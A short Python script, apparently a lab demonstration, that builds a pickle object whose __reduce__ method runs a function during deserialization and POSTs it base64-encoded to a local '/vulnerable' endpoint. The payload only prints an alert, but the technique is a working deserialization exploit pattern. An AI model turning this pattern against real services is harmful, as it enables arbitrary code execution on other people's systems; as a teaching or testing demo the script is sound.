import pickle
import base64
import requests

class Demo:
    def __reduce__(self):
        return (print, ("[ALERT] Method executed during deserialization!",))

payload = pickle.dumps(Demo())

encoded = base64.b64encode(payload)

response = requests.post(
    "http://127.0.0.1:5000/vulnerable",
    data=encoded
)

print(response.text)
